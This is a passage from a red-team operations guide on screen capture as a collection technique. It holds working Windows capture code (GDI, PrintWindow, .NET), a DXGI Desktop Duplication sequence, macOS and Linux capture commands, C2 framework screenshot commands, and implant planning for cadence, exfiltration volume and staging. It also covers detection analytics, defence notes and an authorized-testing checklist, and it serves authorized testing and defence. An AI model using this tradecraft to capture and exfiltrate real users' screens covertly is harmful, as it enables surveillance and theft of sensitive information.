    bf.bfType    = 0x4D42;        /* "BM" */
    bf.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);
    bf.bfSize    = bf.bfOffBits + imageSize;

    FILE *f = fopen("capture.bmp", "wb");
    if (!f) {
        free(pixels);
        return 5;
    }
    fwrite(&bf, 1, sizeof(bf), f);
    fwrite(&bi, 1, sizeof(bi), f);
    fwrite(pixels, 1, imageSize, f);
    fclose(f);
    free(pixels);
    return 0;
}
```

The session and desktop limits — the part that decides real operations:

| Condition | Effect on capture | Planning consequence |
|---|---|---|
| Service / SYSTEM context in Session 0 | Session 0 has been isolated since Windows Vista: it has no interactive desktop. Captures return black or fail outright | Screen capture must run in the interactive user's session and desktop; a SYSTEM implant has to inject into, or spawn into, a user-session process — which is itself a detection event (see C2 table below) |
| Locked workstation | The visible desktop is the lock screen, not the user's work | Frames prove the machine is locked and nothing more; cadence logic should detect the lock state and stop spending exfil budget |
| UAC secure desktop prompt | The prompt renders on a separate secure desktop that ordinary user-desktop processes cannot read | Capture returns the dimmed user desktop or fails for the prompt's duration; no user-mode route captures the secure desktop's contents |
| RDP session | Capture works against the RDP session's own desktop; a disconnected-but-not-logged-off session keeps its last rendered desktop state, and a minimised RDP client on the operator's side is irrelevant — what matters is the session state on the target | "User idle / session disconnected" and "user active" produce very different evidence; record session state (for example from `quser`) alongside every capture set |
| DRM / protected video surfaces | Protected content paths render black rectangles in GDI captures | A black region is a platform statement, not an operator error; report it as such rather than re-tasking aggressively |

#### DXGI Desktop Duplication, developed
The API table above gives the DXGI route one row; this is the row
developed. Desktop Duplication (DXGI 1.2, Windows 8 and later, per
Microsoft Learn) delivers desktop frames as GPU textures, one duplication
object per display output, which is why streaming and remote-desktop
software uses it instead of polling GDI. The call sequence below is the
documented shape — interface and method names verified against Microsoft
Learn's Win32 API reference for this section:

| Step | Call | What happens, and what to get right |
|---|---|---|
| 1 | `D3D11CreateDevice` (d3d11.h) | Create the Direct3D 11 device and its immediate context (`ID3D11Device`, `ID3D11DeviceContext`). The device must belong to the adapter that drives the output being duplicated |
| 2 | `IDXGIDevice::GetAdapter`, then `IDXGIAdapter::EnumOutputs` | Walk from the device to its adapter and enumerate the adapter's outputs; each `IDXGIOutput` is one display output |
| 3 | `IDXGIOutput::QueryInterface` for `IDXGIOutput1` | Desktop Duplication entry points live on the `IDXGIOutput1` interface, not the base output interface |
| 4 | `IDXGIOutput1::DuplicateOutput(device, &duplication)` | Creates the `IDXGIOutputDuplication` for that output. `IDXGIOutputDuplication::GetDesc` then reports the output's size, rotation, and format (`DXGI_OUTDUPL_DESC`; the desktop format is typically `DXGI_FORMAT_B8G8R8A8_UNORM`) |
| 5 | `IDXGIOutputDuplication::AcquireNextFrame(timeoutMs, &frameInfo, &desktopResource)` | Waits up to the timeout for the next frame and returns it as an `IDXGIResource`, with timing/presentation data in `DXGI_OUTDUPL_FRAME_INFO`. Return values that drive the loop: `DXGI_ERROR_WAIT_TIMEOUT` (no new frame yet — loop), and `DXGI_ERROR_ACCESS_LOST` (the duplication is invalid — see step 10). Per Microsoft's remarks, a returned frame may carry only a pointer shape/position update and no new desktop image, so check the frame info before treating a frame as new pixels |
| 6 | `IDXGIResource::QueryInterface` for `ID3D11Texture2D` | The desktop image is a GPU texture. If the consumer can work on the GPU (encode, composite), no CPU copy is needed at all — steps 7–9 are only the readback path |
| 7 | Build a staging texture: copy the desktop texture's `D3D11_TEXTURE2D_DESC` (via `ID3D11Texture2D::GetDesc`), set `Usage = D3D11_USAGE_STAGING`, `CPUAccessFlags = D3D11_CPU_ACCESS_READ`, `BindFlags = 0`, then `ID3D11Device::CreateTexture2D` | The acquired texture is not CPU-readable; a staging texture with the same dimensions and format is the documented readback vehicle |
| 8 | `ID3D11DeviceContext::CopyResource(staging, desktopTexture)` | GPU-side copy of the frame into the staging texture |
| 9 | `ID3D11DeviceContext::Map(staging, 0, D3D11_MAP_READ, 0, &mapped)`, read pixels, then `Unmap` | `D3D11_MAPPED_SUBRESOURCE` gives `pData` and `RowPitch`; rows are pitch-padded, so copy row by row against `RowPitch`, never as one flat block of width × 4 × height. `Map` also synchronises — it blocks until the step 8 copy has completed |
| 10 | `IDXGIOutputDuplication::ReleaseFrame()` | Mandatory before the next `AcquireNextFrame` — calling acquire again first returns `DXGI_ERROR_INVALID_CALL`. On `DXGI_ERROR_ACCESS_LOST` (desktop switch, mode change, DWM transition — Microsoft's documented examples), release the duplication object entirely and repeat from step 4; there is no resume |

Operator notes for this route:
- Per-output means per-monitor planning: a two-monitor target needs two
  duplication objects and two frame loops, and the evidence log should
  record which output each frame came from.
- The staging copy is the cost centre: every frame read back to the CPU
  is a full GPU→CPU transfer, so a DXGI capture loop at frame rate moves
  far more data than the encoded output suggests. On-demand or
  change-driven acquisition (the frame info reports accumulated frames
  and dirty/move regions are available from the duplication object) is
  the proportionate pattern for collection, not a standing full-rate
  readback.
- Access-lost is routine, not an error state to hide: lock transitions,
  UAC secure-desktop switches, and display-mode changes all invalidate
  the duplication, and the re-duplication at step 4 is itself the honest
  signal that the desktop changed underneath the capture.

#### PrintWindow, developed — the per-window route
`PrintWindow` inverts the capture model: instead of copying composited
screen pixels, it asks the target window's own process to render the
window into a device context the caller supplies (the request is
delivered as `WM_PRINT`, or `WM_PRINTCLIENT` for the client area, and
the call is synchronous — it returns when the target has rendered, or
not at all if the target hangs). That is precisely why it succeeds where
a screen-region `BitBlt` fails on occluded windows: `BitBlt` copies what
the compositor shows, so an occluding window's pixels are what a
`BitBlt` of the covered region returns; `PrintWindow` never looks at the
screen, so occlusion is irrelevant to it. The flag that makes it work on
modern windows is `PW_RENDERFULLCONTENT` (0x00000002, Windows 8.1+):
without it, windows whose content is DWM-composited can come back blank
or stale; `PW_CLIENTONLY` (0x00000001) restricts the render to the
client area. Complete pattern — the whole program, capturing one window
by title to a 24-bit BMP:

```c
/* printwindow.c — capture one window to window.bmp, occluded or not
 * Build (MSVC):  cl printwindow.c /link user32.lib gdi32.lib
 * Build (MinGW): gcc printwindow.c -o printwindow.exe -luser32 -lgdi32
 * Usage: printwindow.exe "Exact Window Title"
 */
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char **argv)
{
    if (argc != 2)
        return 1;

    HWND hWnd = FindWindowA(NULL, argv[1]);
    if (!hWnd)
        return 1;

    RECT rect;
    if (!GetWindowRect(hWnd, &rect))
        return 1;
    int width  = rect.right  - rect.left;
    int height = rect.bottom - rect.top;
    if (width <= 0 || height <= 0)
        return 1;

    HDC hWindowDC = GetDC(hWnd);
    if (!hWindowDC)
        return 1;
    HDC hMemoryDC = CreateCompatibleDC(hWindowDC);
    HBITMAP hBitmap = CreateCompatibleBitmap(hWindowDC, width, height);
    if (!hMemoryDC || !hBitmap) {
        if (hBitmap)   DeleteObject(hBitmap);
        if (hMemoryDC) DeleteDC(hMemoryDC);
        ReleaseDC(hWnd, hWindowDC);
        return 1;
    }
    HGDIOBJ hOld = SelectObject(hMemoryDC, hBitmap);

    /* PW_RENDERFULLCONTENT (0x00000002, Windows 8.1 and later): render
     * the window's full content, including DWM-composited regions that
     * a flagless call returns blank. Add PW_CLIENTONLY (0x00000001) to
     * restrict the render to the client area. */
    if (!PrintWindow(hWnd, hMemoryDC, PW_RENDERFULLCONTENT)) {
        SelectObject(hMemoryDC, hOld);
        DeleteObject(hBitmap);
        DeleteDC(hMemoryDC);
        ReleaseDC(hWnd, hWindowDC);
        return 2;
    }

    BITMAPINFOHEADER bi;
    ZeroMemory(&bi, sizeof(bi));
    bi.biSize        = sizeof(BITMAPINFOHEADER);
    bi.biWidth       = width;
    bi.biHeight      = -height;   /* negative height = top-down rows */
    bi.biPlanes      = 1;
    bi.biBitCount    = 24;
    bi.biCompression = BI_RGB;

    DWORD stride    = (DWORD)((width * 3 + 3) & ~3);
    DWORD imageSize = stride * (DWORD)height;
    BYTE *pixels = (BYTE *)malloc(imageSize);
    if (!pixels) {
        SelectObject(hMemoryDC, hOld);
        DeleteObject(hBitmap);
        DeleteDC(hMemoryDC);
        ReleaseDC(hWnd, hWindowDC);
        return 3;
    }

    int lines = GetDIBits(hMemoryDC, hBitmap, 0, (UINT)height, pixels,
                          (BITMAPINFO *)&bi, DIB_RGB_COLORS);

    SelectObject(hMemoryDC, hOld);
    DeleteObject(hBitmap);
    DeleteDC(hMemoryDC);
    ReleaseDC(hWnd, hWindowDC);

    if (lines == 0) {
        free(pixels);
        return 4;
    }

    BITMAPFILEHEADER bf;
    ZeroMemory(&bf, sizeof(bf));
    bf.bfType    = 0x4D42;        /* "BM" */
    bf.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);
    bf.bfSize    = bf.bfOffBits + imageSize;

    FILE *f = fopen("window.bmp", "wb");
    if (!f) {
        free(pixels);
        return 5;
    }
    fwrite(&bf, 1, sizeof(bf), f);
    fwrite(&bi, 1, sizeof(bi), f);
    fwrite(pixels, 1, imageSize, f);
    fclose(f);
    free(pixels);
    return 0;
}
```

Honest limits of this route, so it is not over-promised in a plan:
- The target has to cooperate. `PrintWindow` is a request the owning
  process processes; an application that does not handle the print
  request, or that renders through a path that does not answer it, can
  return blank or partial content even with `PW_RENDERFULLCONTENT` —
  and the call can succeed (nonzero return) while the pixels are still
  black. Verify the pixels, not just the return value.
- Minimised windows are the unreliable case: with no restored size to
  render at, expect failure or a blank frame, and plan the tasking
  around the window being restored or visible-but-occluded instead.
- Protected windows stay protected: content the platform marks for
  protection renders black here exactly as it does in GDI captures.
- The call is synchronous and runs in the target's rendering path, so a
  hung target window hangs the capture call. Task it per window, with
  the timeout owned by the tasking layer, not by hope.

#### The .NET path — Graphics.CopyFromScreen
For managed code, the equivalent of the GDI program above is
`System.Drawing.Graphics.CopyFromScreen` — the route ATT&CK's T1113
description itself names. Per Microsoft Learn, it "performs a bit-block
transfer of the color data, corresponding to a rectangle of pixels, from
the screen to the drawing surface of the Graphics", with overloads taking
`(Point, Point, Size)`, `(int, int, int, int, Size)`, and variants that
add a `CopyPixelOperation`. It is the GDI path in a managed wrapper, so
every session and desktop limit in the table below applies to it
unchanged; what it buys is ergonomics, not reach:

```csharp
// Full-screen capture, managed equivalent of the GDI pattern above.
// System.Drawing.Common; save format and path are the caller's choice.
using System.Drawing;
using System.Drawing.Imaging;
using System.Windows.Forms;

var bounds = Screen.PrimaryScreen.Bounds;
using var bmp = new Bitmap(bounds.Width, bounds.Height);
using (var g = Graphics.FromImage(bmp))
{
    g.CopyFromScreen(bounds.Location, Point.Empty, bounds.Size);
}
bmp.Save("capture.png", ImageFormat.Png);
```

#### Worked tasking table — method × session state × result
The limits table above states each condition's effect in general; this
table works the combinations an operator actually tasks. It is
deliberately consistent with that table — where the two could be read
differently, the limits table governs.

| Capture method | Session state | Result to plan on |
|---|---|---|
| GDI `BitBlt` / .NET `CopyFromScreen` | Unlocked console session | The visible desktop, as composited. The baseline case |
| GDI `BitBlt` / .NET `CopyFromScreen` | Locked workstation | The lock screen only. Detect the lock, stop the cadence, spend no exfil budget |
| GDI `BitBlt` / .NET `CopyFromScreen` | Active RDP session (capture running inside that session) | The RDP session's desktop — capture follows the session the process runs in, not the physical console |
| GDI `BitBlt` / .NET `CopyFromScreen` | Disconnected RDP session | The session's retained, last-rendered desktop state. Real pixels, stale evidence: log them as session state at capture time, never as live user activity |
| GDI `BitBlt` / .NET `CopyFromScreen` | Session 0 (service / SYSTEM) | Black frames or outright failure — no interactive desktop exists there. Task capture into the user session or do not task it |
| DXGI Desktop Duplication | Unlocked console session | A frame stream per output, at the output's own pace; the high-volume route, tasked in bursts |
| DXGI Desktop Duplication | Locked workstation | The desktop switch invalidates the duplication (`DXGI_ERROR_ACCESS_LOST`); after re-duplication, frames are the lock screen, not the user's work — the same evidentiary value as the GDI locked row, at stream cost |
| DXGI Desktop Duplication | Active RDP session (capture running inside that session) | Frames of the RDP session's desktop, as with GDI — the duplication is bound to the caller's session and its outputs |
| DXGI Desktop Duplication | Disconnected RDP session | No new frames are produced to acquire: expect timeouts rather than a live stream. For a still, fall back to the GDI row above and treat the result as stale |
| DXGI Desktop Duplication | Session 0 (service / SYSTEM) | No output desktop to duplicate — the same Session 0 wall as every other route; duplication does not route around session isolation |
| `PrintWindow` (per window) | Unlocked console, target window occluded | The target window's own rendered content — the case this route exists for, and the one where it beats `BitBlt`, which would return the occluding window's pixels |
| `PrintWindow` (per window) | Unlocked console, target window minimised | Unreliable — plan on failure or a blank frame; task when the window is restored, or record the minimised state itself as the finding |
| `PrintWindow` (per window) | Locked workstation / disconnected RDP | The window still exists in its session, and the render request does not depend on the screen — but cooperation is application-dependent. Treat as a lab-verified-per-application capability, never as a promised frame in the plan |
| `PrintWindow` (per window) | Session 0 (service / SYSTEM) | Nothing to target: the windows belong to the interactive session, and a Session 0 process has no handle path to them. Same wall, stated for this route |

Reading the table as a planner: session state decides more than method
choice does. Every method change buys something inside the unlocked,
in-session case (frame rate with DXGI, occlusion immunity with
`PrintWindow`, simplicity with GDI/.NET) and nothing at all across the
Session 0, locked-desktop, and secure-desktop boundaries — which is why
the campaign plan records session state beside every capture set, as the
limits table already requires.

### macOS — screencapture, ScreenCaptureKit, and the TCC wall
| Route | Form | Honest limits |
|---|---|---|
| `screencapture` binary (`/usr/sbin/screencapture`) | The native CLI ATT&CK names; flags verified against the man page below | Inherits the *calling application's* TCC Screen Recording grant — run from an unapproved terminal or agent, it produces nothing useful and may prompt |
| ScreenCaptureKit (`SCScreenshotManager.captureImage` for stills, `SCStream` for frame streams; macOS 12.3+) | Apple's supported programmatic framework: per-display, per-window, or per-application filters via `SCShareableContent` | Requires the Screen Recording TCC grant; this is the only Apple-supported path on current macOS |
| CoreGraphics `CGWindowListCreateImage` / `CGWindowListCreateImageFromArray` | The legacy per-window capture API, used by older tooling (and by MacMa, per ATT&CK's procedure examples) | Deprecated in macOS 14.4 and returns NULL on macOS 15 (Sequoia) and later even with permission granted — legacy implants silently break there; do not plan on it for modern targets |

Verified `screencapture` invocations (flags per the man page):

```
# Silent full-screen capture of all displays (one file per display)
screencapture -x /tmp/shot.png

# Main display only, JPEG format instead of the default PNG
screencapture -x -m -t jpg /tmp/shot.jpg

# A fixed rectangle: x,y,width,height
screencapture -x -R 100,100,800,600 /tmp/region.png

# One window by window id, without its drop shadow
screencapture -x -o -l <windowid> /tmp/window.png

# Delayed capture (seconds), including the cursor
screencapture -x -T 5 -C /tmp/delayed.png
```

Flag reference (man page): `-x` no sound; `-m` main monitor only; `-t`
format (default png; pdf, jpg, tiff and others); `-T` delay in seconds;
`-C` include cursor; `-R` rectangle as x,y,w,h; `-l` capture the window
with the given window id; `-o` omit the window shadow in window mode;
`-i` / `-w` / `-W` are the interactive selection modes and are operator-
attended only — useless to an unattended implant.

The TCC reality, stated plainly: since macOS 10.15 Catalina, screen
recording is a TCC privacy permission (System Settings → Privacy &
Security → Screen & System Audio Recording). The grant attaches to the
responsible application identity, not to the user and not to the binary
that ultimately runs — a capture attempt from a process whose host
application holds no grant fails or returns a desktop-only image, and the
first attempt can surface a system prompt to the user, which is a
user-visible detection event no OPSEC discipline can argue away. macOS 15
added periodic re-confirmation prompts for screen-recording grants, so
even a legitimately granted host application re-announces itself roughly
monthly. Operational consequence: on modern macOS, screen capture is a
capability of the *host application's permission posture* — an implant
running inside an already-granted application inherits it; anything else
asks the user, out loud, on screen.

### Linux — X11 openness, Wayland refusal
| Environment | Route | Verified form | Honest limits |
|---|---|---|---|
| X11 | `scrot` (imlib2-based) | `scrot /tmp/shot.png`; `scrot -u /tmp/focused.png` for the focused window; `scrot -d 5 -q 50 /tmp/shot.jpg` | X11 has no capture permission model: any client that can reach the display (`$DISPLAY` + X authority) can read the root window. Flags per the man page: `-d` delay seconds, `-u` focused window, `-s` interactive select, `-q` quality 1–100 (default 75), `-e` run a command on the saved file |
| X11 | ImageMagick `import` | `import -window root /tmp/shot.png`; `import -window <id> /tmp/window.png` | Same X11 openness; `import` is the tool ATT&CK's detection analytics name alongside `xwd` |
| X11 | `xwd` (X Window Dump) | `xwd -root -silent -out /tmp/shot.xwd` (convert afterwards, e.g. with ImageMagick) | The route ATT&CK's technique description names; output is the XWD format, not a directly viewable image |
| Wayland | xdg-desktop-portal Screenshot / ScreenCast interfaces (D-Bus, compositor-mediated, PipeWire for streams) | No direct command line: the application requests capture from the portal and the compositor's backend performs it | By design there is no "give me the screen" call for arbitrary clients. Depending on compositor and backend, the user may be shown a selection/permission dialog; a sandboxed or remote process cannot silently grant itself access |
| Wayland (wlroots compositors only: Sway, Hyprland, river, …) | `grim`, using the `wlr-screencopy-unstable-v1` protocol | `grim /tmp/shot.png`; `grim -o DP-1 /tmp/output.png` for one output; `grim -g "100,100 800x600" /tmp/region.png` | Works only where the compositor implements wlr-screencopy. GNOME and KDE do not, and `grim` fails there by design, not by misconfiguration |

The planning consequence is asymmetric: on X11, screen capture is a
trivially available collection primitive and its absence from an estate's
detections is a genuine gap; on Wayland, the compositor is a real control,
and an operation plan should record which of the two portal outcomes the
target's desktop actually presents (silent grant via a pre-approved portal
permission, user dialog, or outright failure) instead of assuming the X11
result.

### How mainstream C2 frameworks expose it
Only what is publicly documented is listed. The pattern to notice: every
framework treats capture as a job against a *user-session process*, for
exactly the Session 0 reasons above.

| Framework | Documented capability |
|---|---|
| Cobalt Strike (S0154) | Beacon commands `screenshot [pid] <x86\|x64>` — injects a screen-capture stub into the specified process for a bounded runtime; `printscreen` takes a single shot via the PrintScr method; `screenwatch` takes periodic screenshots. Captures are viewed in the team server's Screenshots view |
| Metasploit / Meterpreter | The `screenshot` command captures the current desktop of the session's desktop context; `screenshare` provides a live view in current versions. Meterpreter's desktop awareness (which session/desktop it is in) is part of its documented post-exploitation model |
| Sliver | The `screenshot` command in a session or beacon returns a PNG capture from the implant's host |
| Havoc (S1229) | Documented in ATT&CK as capable of capturing screenshots on compromised hosts |

Framework documentation is also the honest source for the operational
ceiling: all of them capture the desktop of the process context they can
reach, at the moment they are tasked. None of them documents a way around
a locked workstation, a secure desktop, or macOS TCC — because there isn't
one at that layer.

### Operational considerations
| Consideration | Reality to plan against |
|---|---|
| Cadence | Periodic capture (the documented malware pattern ranges from every 30 seconds in an initial burst to every few minutes at steady state) multiplies every other cost in this table. Event-driven capture — on window-title change, on application focus, on user activity resuming — collects the same evidence at a fraction of the volume and is the profile-realistic choice for a patient operation |
| Frame size | One raw 1920×1080 32-bit frame is 8,294,400 bytes (~8.3 MB) before encoding. PNG of a typical desktop compresses to the hundreds-of-KB range; JPEG at moderate quality to the tens-to-low-hundreds of KB, at the cost of text legibility — and text legibility is usually the entire point of the capture. Measure on the target's real desktop; do not budget from these orders of magnitude alone |
| Exfil weight | At one JPEG frame per minute, a working day is roughly 500 frames and tens of MB through the C2 channel — a volume anomaly on any host whose baseline is not image-heavy. Screen capture is therefore normally an on-demand or short-burst capability in a low-noise operation, not a standing collection |
| Disk staging | Frames written to disk before exfiltration create Sysmon 11 file-create events with image extensions in operator-shaped paths, plus recoverable deleted files. In-memory capture-to-channel avoids the file artefacts and loses everything if the channel drops; the choice is recorded in the evidence plan either way |
| User visibility | On Windows the capture itself is silent; on macOS the TCC prompt and periodic re-confirmation are user-visible by platform design; a visible screen flash or shutter behaviour belongs to specific tools, not to the APIs above. Never promise "invisible" without naming the platform |
| Evidence value decay | A screenshot proves a moment. For objective proof, pair the frame with host, user, session state, and a trusted timestamp in the operator log — the campaign walkthrough earlier in this file uses exactly that standard for its marker proof |

### Detection and defence notes
ATT&CK's detection strategy for T1113 (DET0346) is stated in three
analytics, paraphrased faithfully here: (AN0980) unusual use of screen
capture APIs such as CopyFromScreen, or of command-line tools, to write
image files to disk; (AN0981) invocation of built-in commands like
`screencapture`, or use of undocumented APIs, from suspicious parent
processes; (AN0982) use of tools like `xwd` or `import` to generate
screenshots, especially under non-GUI parent processes. The through-line
is the same relational analytic as the LOLBin section: the capture call is
legitimate software behaviour, so detection keys on *who called it, from
what parent, in what session, and where the image went*.

| Surface | What defenders actually get |
|---|---|
| Process telemetry (Sysmon 1 / EDR) | Execution of `screencapture`, `scrot`, `xwd`, `import`, or an implant process loading the capture path — with parentage. A screenshot tool under a service, an Office child, or a non-GUI parent is the high-fidelity form |
| File telemetry (Sysmon 11) | Image files appearing at cadence in temp/public folders; repeated same-size writes are a cadence signature even with randomised names |
| API / ETW visibility — assessed honestly | There is no standard Windows event that says "a screenshot was taken." EDR products infer capture from API-call telemetry (GDI/DXGI call patterns in monitored processes) and from the file/network artefacts around it; coverage varies by product and by whether the capturing process is one the EDR instruments. A plan that claims "ETW will/won't see this" without naming the specific product's documented telemetry is overclaiming in both directions |
| macOS | The TCC grant itself is the audit artefact: which application identities hold Screen Recording permission is enumerable (and is itself a hardening review item), and the permission prompts are user-reported events |
| Network | The exfil side is usually the loudest part: periodic similar-size uploads from a workstation process to a first-seen destination is a C2 analytic that does not depend on detecting the capture at all |

Defence summary for the report: preventive control is weak by platform
design on Windows and X11 (the APIs are features), strong by platform
design on macOS (TCC) and Wayland (portal mediation) — which means the
same technique tests three different control philosophies on three
platforms, and the finding should say which philosophy the estate is
actually relying on. Detection investment belongs in parentage analytics
on capture tools, cadence analytics on image-file creation, TCC grant
review on macOS, and egress analytics on the frames' journey out — in
that order of reliability.


## Self-check
Before closing an operation, confirm each item in writing:
- [ ] Authorization record is complete, signed, and stored with the report.
- [ ] Scope, out-of-scope list, and abort conditions were recorded before any active step.
- [ ] The objective, success criteria, and failure criteria are stated in one place.
- [ ] Every phase of the workflow was logged with timestamps in one time zone.
- [ ] C2 infrastructure inventory exists and teardown is verified, not assumed.
- [ ] Every persistence mechanism appears in the cleanup register with removal proof.
- [ ] Evidence supports every finding, in Evidence -> Finding -> Path order.
- [ ] Detection status is marked for every step of the attack path.
- [ ] Blocked and abandoned paths are reported, not only successful ones.
- [ ] Data collected is minimal, redacted, encrypted, and scheduled for disposal.
- [ ] Cleanup was verified jointly with the white cell, host by host.
- [ ] Recommendations name a specific control change and a proposed owner.
- [ ] A retest plan exists, and its path will differ from the original.
- [ ] No artefact, account, or access from this operation remains in the target.
- [ ] Every named technique in this file is real and sourceable; nothing is invented for length.

### Operation close-out — final sequence
| Order | Action | Proof |
|---|---|---|
| 1 | Freeze operator activity; final timeline export | Timeline file hash in scribe log |
| 2 | Execute cleanup register top to bottom | Per-item removal proof |
| 3 | Joint host-by-host verification with white cell | Signed attestation |
| 4 | Infrastructure teardown in reverse sensitivity order | Teardown log vs inventory |
| 5 | Defender briefing with correlated timeline | Briefing attendance + materials filed |
| 6 | Report delivery + purple replay scheduling | Delivery receipt |
| 7 | Lessons-learned session; retest dates agreed | Session record filed with report |

Retest dates are tracked as commitments, not aspirations: each date has a named owner, a defined varied path, and a pass condition written before the original operation closes.

## Sources & references
- MITRE ATT&CK Enterprise — Tactics (TA0043, TA0042, TA0001, TA0002, TA0003, TA0004, TA0005, TA0006, TA0007, TA0008, TA0009, TA0011, TA0010, TA0040) and Techniques T1566, T1078, T1190, T1195, T1199, T1059, T1053, T1547, T1136, T1137, T1548, T1068, T1562, T1027, T1036, T1055, T1003, T1558, T1110, T1087, T1018, T1135, T1082, T1021, T1550, T1005, T1039, T1560, T1071, T1573, T1105, T1041, T1567, T1621, T1074 — attack.mitre.org (technique and tactic pages, data sources, and detection guidance).
- MITRE ATT&CK Groups — APT29 (G0016), APT28 (G0007), FIN7 (G0046), Lazarus Group (G0032), Volt Typhoon (G1017), Scattered Spider (G1015); Software — Cobalt Strike (S0154), Mimikatz (S0002) — attack.mitre.org/groups and /software.
- NIST SP 800-115, Technical Guide to Information Security Testing and Assessment — authorisation, planning, and reporting structure for security testing.
- NIST CSRC Glossary (CNSSI 4009-2022 definitions) — red team, blue team, white team definitions.
- ECB TIBER-EU Framework (updated February 2025, aligned with DORA TLPT) and DORA Articles 26-27 — control-team model, threat-intelligence-based red teaming, mandatory purple teaming in TLPT.
- OSFI Intelligence-led Cyber Resilience Testing (I-CRT) Framework — control and coordination requirements for threat-led testing in systemically important institutions.
- Microsoft Defender / Sysmon documentation (Microsoft Learn) — Sysmon event IDs 1, 3, 7, 10, 11, 12-14, 22, 25; Windows Security events 4624, 4663, 4698, 4720, 4768, 4769, 5140, 5145.
- FireEye / Mandiant and Microsoft reporting on the SolarWinds / SUNBURST supply-chain compromise (2020) — identity-anomaly detection lessons.
- Public post-mortem and regulator material on the Capital One (2019) and Target (2013) breaches — collection-tempo and third-party-path lessons, generalised to patterns.
- SigmaHQ Sigma rule repository (as a detection index only) — correlation patterns for logon, share-access, and LDAP discovery analytics referenced at concept level.



Primary entry points (verified):

- [MITRE ATT&CK, Tactics: Enterprise](https://attack.mitre.org/tactics/enterprise/) — tactic index for the TA IDs cited above.
- [MITRE ATT&CK, Groups](https://attack.mitre.org/groups/) — group records (G0016, G0007, G0046, G0032, G1017, G1015).
- [MITRE ATT&CK, Software](https://attack.mitre.org/software/) — software records (S0154, S0002).
- [MITRE ATT&CK, Phishing (T1566)](https://attack.mitre.org/techniques/T1566/) — initial-access technique page, data sources and detections.
- [MITRE ATT&CK, Valid Accounts (T1078)](https://attack.mitre.org/techniques/T1078/) — identity-abuse technique page.
- [NIST SP 800-115, Technical Guide to Information Security Testing and Assessment](https://csrc.nist.gov/pubs/sp/800/115/final) — authorisation, planning and reporting structure.
- [NIST CSRC Glossary](https://csrc.nist.gov/glossary) — red/blue/white team definitions.
- [ECB, TIBER-EU framework](https://www.ecb.europa.eu/paym/cyber-resilience/tiber-eu/html/index.en.html) — threat-intelligence-based ethical red teaming entry point.
- [Regulation (EU) 2022/2554 (DORA), EUR-Lex](https://eur-lex.europa.eu/eli/reg/2022/2554/oj) — Articles 26-27 threat-led penetration testing.
- [Microsoft Learn, Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) — Sysmon event schema cited for telemetry.
- [SigmaHQ, Sigma rule repository](https://github.com/SigmaHQ/sigma) — detection-pattern index referenced at concept level.

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*
